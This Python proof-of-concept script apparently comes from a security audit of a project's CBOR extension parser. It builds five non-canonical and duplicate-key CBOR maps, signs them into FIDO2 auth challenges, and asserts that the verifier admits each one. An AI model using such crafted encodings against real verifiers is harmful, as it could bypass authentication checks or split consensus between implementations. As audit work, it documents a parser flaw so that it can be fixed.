#!/usr/bin/env python3
"""
PoC 05 [HIGH]: CBOR Extension Parser (`_cbor_consume_item` / `_is_valid_cbor_map`,
  tools/seallink_ref.py:1166-1251) Accepts Non-Canonical Lengths and Semantically
  Duplicate Map Keys (RFC 8949 §5.6 & CTAP2 §6 Violation -> Cross-Language Consensus Split)

Bug:
  1. _cbor_consume_item() accepts non-minimal argument encodings (e.g. ai=24 with val<24,
     ai=25 with val<256, ai=26 with val<65536, ai=27 with val<2^32).
  2. Map key deduplication (L1224-1233) checks `k_raw in seen_keys` on raw encoded bytes
     instead of decoded/canonical CBOR keys.

Result:
  All 4 semantically-duplicate CBOR maps below are INVALID per RFC 8949 §5.6 (and CTAP2
  canonical CBOR), rejected by strict Rust/Go/Python CBOR decoders, yet ADMITTED by
  Tier1Verifier.verify_wire_bytes() and verify_auth_challenge()!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(f"poc05:{label}".encode()).hex()


def main() -> None:
    fx = rm._base_invocation_fixture()
    chain = sv.ChainView(copy.deepcopy(fx["chain"]))
    now = chain.now
    verifier = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS_MAIN,
        enabled_modules={"core", "webauthn-fido2"},
    )
    sk = sl.deterministic_p256_privkey("poc05-p256")
    pk = sl.p256_compressed_pubkey(sk)

    bad_cbor_cases = [
        (
            "dup-text-key-nonminimal-len",
            # {"a": true, "a": false} using 0x61 'a' (minimal) vs 0x78 0x01 'a' (non-minimal 1B len)
            bytes.fromhex("a26161f5780161f4"),
            '{"a": true, "a": false} (duplicate text key via ai=1 vs ai=24)',
        ),
        (
            "dup-int-key-nonminimal-int",
            # {1: true, 1: false} using 0x01 vs 0x18 0x01
            bytes.fromhex("a201f51801f4"),
            "{1: true, 1: false} (duplicate integer key via ai=1 vs ai=24)",
        ),
        (
            "dup-nested-map-key-reordered",
            # {{1: 2, 3: 4}: "x", {3: 4, 1: 2}: "y"} — minimal encodings, identical semantic map keys!
            bytes.fromhex("a2a2010203046178a2030401026179"),
            '{{1:2, 3:4}: "x", {3:4, 1:2}: "y"} (duplicate nested map key in different order)',
        ),
        (
            "dup-float-key-16-vs-32",
            # {0.0: true, 0.0: false} using float16 (f9 00 00) vs float32 (fa 00 00 00 00)
            bytes.fromhex("a2f90000f5fa00000000f4"),
            "{0.0: true, 0.0: false} (duplicate float key float16 vs float32)",
        ),
        (
            "noncanonical-map-len-8byte",
            # 8-byte length encoding (ai=27) for 1-entry map {0: false}
            bytes.fromhex("bb000000000000000100f4"),
            "{0: false} with 8-byte non-minimal map header (ai=27)",
        ),
    ]

    for idx, (label, ext_cbor, desc) in enumerate(bad_cbor_cases, 1):
        assert sl._is_valid_cbor_map(ext_cbor) is True, f"Expected _is_valid_cbor_map True for {label}"
        nonce = _h32(f"n-{label}")
        j = sv.FencedJournal(journal_id=_h32(f"j-{label}"))
        j.auth_nonces[nonce] = {"expires_at": now + 60, "issued_at": now, "service_id": "sso.example.org", "used": False}
        payload = {
            "auth_alg": "fido2-es256",
            "auth_pubkey": pk,
            "expires_at": now + 60,
            "genesis": GENESIS_MAIN,
            "issued_at": now,
            "network": "main",
            "nonce": nonce,
            "rp_id": "example.org",
            "service_id": "sso.example.org",
            "type": "seallink-auth-challenge/1",
        }
        env = sl.sign_envelope(
            payload,
            [sk],
            alg="fido2-es256",
            rp_id="example.org",
            origin="https://sso.example.org",
            fido2_flags=0x85,  # UP=1, UV=1, ED=1
            extensions_cbor=ext_cbor,
        )
        ok_w, w_res = verifier.verify_wire_bytes(sl.jcs_encode(env))
        assert ok_w, f"wire check failed for {label}: {w_res}"
        res = verifier.verify_auth_challenge(env, chain, j, "sso.example.org")
        print(f"[{idx}] {desc}\n    hex={ext_cbor.hex()} -> verify_wire_bytes=OK, verify_auth_challenge={res.verdict}")
        assert res.verdict == "ADMIT"

    print("\nCONFIRMED HIGH: All 5 invalid/duplicate-key/non-canonical CBOR extension maps ADMITTED!")


if __name__ == "__main__":
    main()
